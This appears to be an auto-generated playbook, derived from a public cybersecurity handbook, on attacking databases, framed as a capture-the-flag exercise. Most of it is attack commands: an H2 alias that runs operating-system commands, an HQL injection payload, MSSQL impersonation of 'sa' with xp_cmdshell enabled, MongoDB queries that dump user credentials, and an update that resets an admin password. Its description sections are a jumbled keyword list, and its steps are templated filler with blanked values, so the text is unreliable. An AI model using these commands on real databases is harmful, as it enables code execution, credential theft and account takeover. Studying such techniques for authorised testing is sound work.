# Database Assessment

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9923FCA48FE313B7`
> Repository: 0xsyr0/Awesome-Cybersecurity-Handbooks
> Original path: handbooks/04_database_assessment.md
> Source: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/04_database_assessment.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

H2 Hibernate Query Language Injection (HQLi) impacket-mssqlclient MongoDB MDB Tools MSSQL MySQL mysqldump Neo4j NoSQL Injection PostgreSQL Redis SQL sqlcmd SQL Injection (SQLi) sqlite3 sqlmap sqlmap Websocket Proxy sqsh XPATH Injection

## Concept

H2 Hibernate Query Language Injection (HQLi) impacket-mssqlclient MongoDB MDB Tools MSSQL MySQL mysqldump Neo4j NoSQL Injection PostgreSQL Redis SQL sqlcmd SQL Injection (SQLi) sqlite3 sqlmap sqlmap Websocket Proxy sqsh XPATH Injection

## Objective

Reproduce the documented solution for Database Assessment and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Code Execution
- Hibernate Query Language Injection (HQLi)
- Common Commands
- Connection

## Tools

sqlmap, curl, netcat, python, file, impacket, responder

## Phases

### analysis: Code Execution

Perform the documented Code Execution step.

```bash
CREATE ALIAS EXECVE AS $$ String execve(String cmd) throws java.io.IOException { java.util.Scanner s = new java.util.Scanner(Runtime.getRuntime().exec(cmd).getInputStream()).useDelimiter("\\\\A"); return s.hasNext() ? s.next() : ""; }$$;
```

**Expected:** CALL EXECVE('id')

### exploitation: Hibernate Query Language Injection (HQLi)

Perform the documented Hibernate Query Language Injection (HQLi) step.

```bash
uid=x' OR SUBSTRING(username,1,1)='m' and ''='&auth_primary=x&auth_secondary=962f4a03aa7ebc0515734cf398b0ccd6
```

### analysis: Common Commands

Perform the documented Common Commands step.

```bash
SQL> enum_logins
SQL> enum_impersonate
```

### analysis: Connection

Perform the documented Connection step.

```bash
impacket-mssqlclient @
impacket-mssqlclient @ -windows-auth
impacket-mssqlclient -k -no-pass 
impacket-mssqlclient /:@ -windows-auth
```

### analysis: Connection (command 2)

Perform the documented Connection step.

```bash
export KRB5CCNAME=.ccache
impacket-mssqlclient -k .
```

### privilege_escalation: Privilege Escalation

Perform the documented Privilege Escalation step.

```bash
SQL> exec_as_login sa
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami
```

### analysis: Client Installation

Perform the documented Client Installation step.

**Expected:** $ sudo apt-get install mongodb-clients

### analysis: Usage

Perform the documented Usage step.

**Expected:** $ mongo "mongodb://localhost:27017"

### analysis: Common Commands

Perform the documented Common Commands step.

```bash
use ;
show tables;
show collections;
db.system.keys.find();
db.users.find();
db.getUsers();
db.getUsers({showCredentials: true});
db.accounts.find();
db.accounts.find().pretty();
use admin;
```

### analysis: User Password Reset to "12345"

Perform the documented User Password Reset to "12345" step.

```bash
db.getCollection('users').update({username:"admin"}, { $set: {"services" : { "password" : {"bcrypt" : "$2a$10$n9CM8OgInDlwpvjLKLPML.eizXIzLlRtgCh3GRLafOdR9ldAUh/KG" } } } })
```

### analysis: MDB Tools

https://github.com/mdbtools/mdbtools

```bash
=> list tables     // show tables
=> go              // executes commands
```

### analysis: MDB Tools (command 2)

https://github.com/mdbtools/mdbtools

```bash
mdb-sql
```

## Source

- Repository: `0xsyr0/Awesome-Cybersecurity-Handbooks`
- Path: `handbooks/04_database_assessment.md`
- Commit: `c5672bdd871a4f128abb237eaf677770874d5651`
- URL: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/04_database_assessment.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
